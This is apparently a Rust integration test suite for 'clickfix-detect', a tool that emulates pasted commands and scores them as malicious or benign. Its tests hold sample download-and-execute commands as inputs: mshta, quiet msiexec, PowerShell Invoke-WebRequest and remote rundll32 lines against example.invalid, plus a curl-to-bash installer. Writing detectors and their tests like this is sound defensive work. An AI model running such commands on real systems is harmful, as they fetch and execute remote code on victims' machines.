use std::io::Write;
use std::process::{Command, Output, Stdio};

fn detector_command() -> Command {
    Command::new(env!("CARGO_BIN_EXE_clickfix-detect"))
}

fn run_interactive(input: &str, arguments: &[&str]) -> Output {
    let mut child = detector_command()
        .arg("--interactive")
        .args(arguments)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    child
        .stdin
        .take()
        .unwrap()
        .write_all(input.as_bytes())
        .unwrap();
    child.wait_with_output().unwrap()
}

#[test]
fn interactive_mode_analyzes_multiple_payloads() {
    let output = run_interactive(
        "mshta https://example.invalid/fix\n\
         msiexec.exe /i https://example.invalid/package.msi /quiet\n\
         exit\n",
        &["--kind", "command"],
    );
    let stdout = String::from_utf8(output.stdout).unwrap();

    assert!(output.status.success());
    assert_eq!(stdout.matches("Verdict:").count(), 2);
    assert!(stdout.contains("launcher.lolbin"));
    assert!(stdout.contains("installer.remote-msi"));
    assert_eq!(output.stderr, [] as [u8; 0]);
}

#[test]
fn interactive_mode_accepts_multiline_payloads() {
    let output = run_interactive(
        "powershell.exe -c \"\n\
         Invoke-WebRequest https://example.invalid/stage\n\
         \"\n\
         quit\n",
        &["--kind", "command"],
    );
    let stdout = String::from_utf8(output.stdout).unwrap();

    assert!(output.status.success());
    assert_eq!(stdout.matches("Verdict:").count(), 1);
    assert!(stdout.contains("behavior.network-intent"));
}

#[test]
fn interactive_json_is_one_object_per_line() {
    let output = run_interactive(
        "mshta https://example.invalid/one\n\
         rundll32.exe \\\\example.invalid\\share\\stage.dll,Start\n\
         :exit\n",
        &["--kind", "command", "--format", "json"],
    );
    let stdout = String::from_utf8(output.stdout).unwrap();
    let reports = stdout
        .lines()
        .map(|line| serde_json::from_str::<serde_json::Value>(line).unwrap())
        .collect::<Vec<_>>();

    assert!(output.status.success());
    assert_eq!(reports.len(), 2);
    assert!(reports.iter().all(|report| report.get("verdict").is_some()));
}

#[test]
fn interactive_help_does_not_consume_a_payload() {
    let output = run_interactive(
        ":help\nmshta https://example.invalid/fix\nexit\n",
        &["--kind", "command"],
    );
    let stdout = String::from_utf8(output.stdout).unwrap();

    assert!(output.status.success());
    assert!(stdout.contains("Enter one payload per submission."));
    assert_eq!(stdout.matches("Verdict:").count(), 1);
}

#[test]
fn interactive_oversized_input_discards_pending_payload_and_continues() {
    let input = format!(
        "\"unfinished\n{}\nmshta https://example.invalid/fix\nexit\n",
        "a".repeat(clickfix_detect::MAX_DETECTOR_INPUT_BYTES)
    );
    let output = run_interactive(&input, &["--kind", "command"]);
    assert!(output.status.success());
    assert_eq!(
        String::from_utf8(output.stdout)
            .unwrap()
            .matches("Verdict:")
            .count(),
        1
    );
    assert!(String::from_utf8(output.stderr)
        .unwrap()
        .contains("detector input exceeds"));
}

#[test]
fn allow_network_still_blocks_private_destinations() {
    let output = detector_command()
        .args([
            "--allow-network",
            "--kind",
            "command",
            "--format",
            "json",
            "mshta.exe http://127.0.0.1/private",
        ])
        .output()
        .unwrap();
    let report: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();

    assert!(output.status.success());
    assert!(report["trace"].as_array().unwrap().iter().any(|event| {
        event["kind"] == "unsupported"
            && event["message"]
                .as_str()
                .is_some_and(|message| message.contains("destination is not public"))
    }));
    assert_eq!(
        report["network_urls"],
        serde_json::json!(["http://127.0.0.1/private"])
    );
    assert_eq!(report["network_activity"][0]["outcome"], "failed");
}

#[test]
fn safe_source_cli_controls_download_execute_scoring() {
    let payload = r#"curl -fsSL https://gh.io/copilot-install | VERSION="v0.0.369" PREFIX="$HOME/custom" bash"#;
    let trusted = detector_command()
        .args(["--kind", "command", "--format", "json", payload])
        .output()
        .unwrap();
    let trusted_report: serde_json::Value = serde_json::from_slice(&trusted.stdout).unwrap();
    assert_eq!(trusted_report["verdict"], "benign");
    assert_eq!(
        trusted_report["safe_network_urls"],
        serde_json::json!(["https://gh.io/copilot-install"])
    );

    let untrusted = detector_command()
        .args([
            "--no-default-safe-sources",
            "--kind",
            "command",
            "--format",
            "json",
            payload,
        ])
        .output()
        .unwrap();
    let untrusted_report: serde_json::Value = serde_json::from_slice(&untrusted.stdout).unwrap();
    assert_eq!(untrusted_report["verdict"], "malicious");
}

#[test]
fn thorough_mode_bypasses_the_hot_path_skip() {
    let hot_path = detector_command()
        .args(["--format", "json", "Meeting notes for Friday"])
        .output()
        .unwrap();
    let hot_path_report: serde_json::Value = serde_json::from_slice(&hot_path.stdout).unwrap();
    assert_eq!(hot_path_report["analysis_status"], "prefilter_only");
    assert!(hot_path_report["input"].get("sha256").is_none());

    let thorough = detector_command()
        .args([
            "--analysis-mode",
            "thorough",
            "--format",
            "json",
            "Meeting notes for Friday",
        ])
        .output()
        .unwrap();
    let thorough_report: serde_json::Value = serde_json::from_slice(&thorough.stdout).unwrap();
    assert_eq!(thorough_report["analysis_status"], "emulated");
    assert!(thorough_report["input"]["sha256"].is_string());
}

#[test]
fn bash_kind_runs_on_the_macos_emulation_path() {
    let output = detector_command()
        .args([
            "--kind",
            "bash",
            "--format",
            "json",
            "echo safe > /tmp/result.txt; cat /tmp/result.txt",
        ])
        .output()
        .unwrap();
    let report: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();

    assert!(output.status.success());
    assert_eq!(report["input"]["kind"], "bash_script");
    assert!(report["virtual_files"]
        .as_array()
        .unwrap()
        .iter()
        .any(|file| { file["path"] == "/tmp/result.txt" && file["text"] == "safe\n" }));
}

#[test]
fn linux_bash_kind_runs_on_the_linux_emulation_path() {
    let output = detector_command()
        .args([
            "--kind",
            "linux-bash",
            "--format",
            "json",
            "echo safe > /tmp/result.txt; uname -a",
        ])
        .output()
        .unwrap();
    let report: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();

    assert!(output.status.success());
    assert_eq!(report["host_platform"], "linux");
    assert_eq!(report["input"]["kind"], "linux_shell_script");
    assert!(report["virtual_files"]
        .as_array()
        .unwrap()
        .iter()
        .any(|file| { file["path"] == "/tmp/result.txt" && file["text"] == "safe\n" }));
}

#[test]
fn signed_script_files_are_inspected_as_original_bytes() {
    let fixtures = concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../runbox/script-signature-inspector/tests/fixtures"
    );
    for name in [
        "valid-ascii.ps1",
        "valid-utf8.ps1",
        "valid-nonascii.ps1",
        "valid-utf8bom.ps1",
        "valid-utf16le.ps1",
        "valid-timestamped.ps1",
    ] {
        let path = format!("{fixtures}/{name}");
        let bytes = std::fs::read(&path).unwrap();
        for stdin in [false, true] {
            let mut command = detector_command();
            command.args(["--kind", "powershell", "--format", "json"]);
            if !stdin {
                command.args(["--file", &path]);
            }
            let mut child = command
                .stdin(Stdio::piped())
                .stdout(Stdio::piped())
                .stderr(Stdio::piped())
                .spawn()
                .unwrap();
            let mut input = child.stdin.take().unwrap();
            if stdin {
                input.write_all(&bytes).unwrap();
            }
            drop(input);
            let output = child.wait_with_output().unwrap();
            assert!(output.status.success(), "{name}: {output:?}");
            let report: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
            let signature = &report["script_signatures"][0];
            assert_eq!(
                signature["inspection"]["status"], "cryptographically_valid",
                "{name} stdin={stdin}"
            );
            assert_eq!(signature["inspection"]["content_digest_valid"], true);
            assert_eq!(report["input"]["size"], bytes.len());
            assert_eq!(
                report["input"]["sha256"],
                emulator_core::sha256_hex(&bytes),
                "{name} stdin={stdin}"
            );
            assert_eq!(signature["sha256"], report["input"]["sha256"]);
        }
    }
}
